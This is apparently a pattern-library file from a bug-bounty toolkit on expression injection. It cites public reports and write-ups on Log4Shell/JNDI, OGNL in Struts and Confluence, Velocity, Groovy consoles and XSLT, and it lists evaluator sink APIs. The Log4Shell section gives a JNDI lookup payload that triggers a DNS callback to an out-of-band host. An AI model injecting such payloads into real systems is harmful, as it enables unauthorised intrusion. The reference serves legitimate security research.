# hunt-expression-injection — Pattern Library

> Patterns and verifiable public examples behind `hunt-expression-injection`, distilled from the HackerOne reports on expression language, OGNL, SpEL, Velocity, Groovy, JNDI lookups and XSLT, the CodeQL sink catalogues paid through a security-lab bounty, and Pentester Land write-ups tagged OGNL, JNDI or XSLT injection. Targets are genericized. More with `cbh kb search "ognl injection" --kind report` and `cbh kb cve CVE-2021-44228`.

Expression injection is code injection through an **evaluator the application already embeds**: a Java expression language (EL, OGNL, SpEL, MVEL, JEXL), a script engine (Groovy, Nashorn), a logging lookup (`${jndi:...}`), or a transformation language (XSLT). The input does not need a template file (`hunt-ssti`) or a serialized object (`hunt-deserialization`); it only needs to reach a string the evaluator parses. Most findings on bug bounty programs are **known framework CVEs on unpatched hosts**; the original research is in finding new sinks in application code.

## Cited Public Examples

### Logging lookups (JNDI, Log4Shell)
- **Source:** Log4Shell confirmed on an internet-facing service ($1,000, <https://hackerone.com/reports/1425474>); on a reviews widget (<https://hackerone.com/reports/1427589>); on telecom portals (<https://hackerone.com/reports/1425563>, <https://hackerone.com/reports/1425565>); JNDI injection through an outdated component on a forum (<https://hackerone.com/reports/1430622>); further unpatched hosts (<https://hackerone.com/reports/1442644>, <https://hackerone.com/reports/1429014>, <https://hackerone.com/reports/1438393>, <https://hackerone.com/reports/1423496>, <https://hackerone.com/reports/1631364>, <https://hackerone.com/reports/1631370>, <https://hackerone.com/reports/1431624>); Kafka Connect RCE through a JAAS `JndiLoginModule` configuration ($5,000, <https://hackerone.com/reports/1529790>).
- **Pattern shape:** Any string that is logged — headers, usernames, search terms — is parsed for `${...}` lookups; `jndi:ldap://` fetches and instantiates a remote object. Configuration fields that accept JNDI names are a second door.
- **Key trick:** Use a unique out-of-band hostname per injection point (`${jndi:dns://<id>.oob.yours.example/a}`) so the DNS callback names the field that was logged.

### OGNL (Struts, Confluence)
- **Source:** Struts2 S2-045 RCE through the `Content-Type` header (<https://hackerone.com/reports/1070532>); Confluence OGNL injection CVE-2021-26084 on two hosts (<https://hackerone.com/reports/1327769>, <https://hackerone.com/reports/1327701>).
- **Pattern shape:** A framework evaluates request values as OGNL (double evaluation, error-message rendering, tag attributes).

### Template and script engines exposed as features
- **Source:** Apache Solr RCE via the Velocity response writer (<https://hackerone.com/reports/822002>); RCE in a CLI's Velocity template library through prototype chain traversal (<https://hackerone.com/reports/3897236>); an exposed Groovy console (<https://hackerone.com/reports/672243>).
- **Pattern shape:** An administrative or debug feature evaluates code by design and is reachable.

### XSLT
- **Source:** reading arbitrary XML files on query-service backends via XSLT `document()` (<https://hackerone.com/reports/19677>) and ASCII files via `unparsed-entity-uri()` with parameter entities (<https://hackerone.com/reports/19678>).
- **Pattern shape:** User-supplied stylesheets, or stylesheets built from user input, run with file and network access enabled.

### Sink catalogues (static analysis, bounty-paid)
- **Source:** CodeQL queries for JEXL (<https://hackerone.com/reports/1118508>, $4,500), JNDI (<https://hackerone.com/reports/892465>), MVEL (<https://hackerone.com/reports/894870>), SpEL (<https://hackerone.com/reports/896298>), OGNL (<https://hackerone.com/reports/917455>), Jakarta EL (<https://hackerone.com/reports/1175842>), XSLT (<https://hackerone.com/reports/974368>), Groovy (<https://hackerone.com/reports/1175840>) and Struts development mode (<https://hackerone.com/reports/1117608>).
- **Pattern shape:** Each query names the evaluator API (`parseExpression`, `Ognl.getValue`, `MVEL.eval`, `JexlEngine.createExpression`, `InitialContext.lookup`, `TransformerFactory.newTransformer`, `GroovyShell.evaluate`) — the list to grep for in a white-box review (`whitebox-code-audit`).

### Write-ups and research (cited by URL)
- Unauthenticated RCE on a mobile device management server through JNDI: <https://blog.orange.tw/2020/09/how-i-hacked-facebook-again-mobileiron-mdm-rce.html>
- Confluence OGNL injection CVE-2023-22527: <https://blog.projectdiscovery.io/atlassian-confluence-ssti-remote-code-execution/>
- Bypassing OGNL sandboxes: <https://github.blog/2023-01-27-bypassing-ognl-sandboxes-for-fun-and-charities/>
- Struts RCE through double OGNL evaluation: <https://mc0wn.blogspot.com/2021/04/exploiting-struts-rce-on-2526.html>, <https://mc0wn.blogspot.com/2022/11/rce-on-apache-struts-2530.html>
- XSLT injection in a SAML implementation (CVE-2022-47966): <https://blog.viettelcybersecurity.com/saml-show-stopper/>
- XSLT, XXE and XPath to RCE in a forms product: <https://labs.watchtowr.com/orbeon-forms-the-final-form/>
- Log4Shell on a large search provider ($1,337): <https://medium.com/@amnotacat/log4shell-in-google-1337-00-144684269bf8>
- Log4j found through static code analysis: <https://medium.com/@pranav-gajjar/how-did-i-find-log4j-vulnerability-via-static-code-analysis-and-received-bounty-94f4d86cea88>
- Solr RCE from an exposed administration interface: <https://blog.scrt.ch/2023/05/01/solr-rce-from-exposed-administration-interface/>
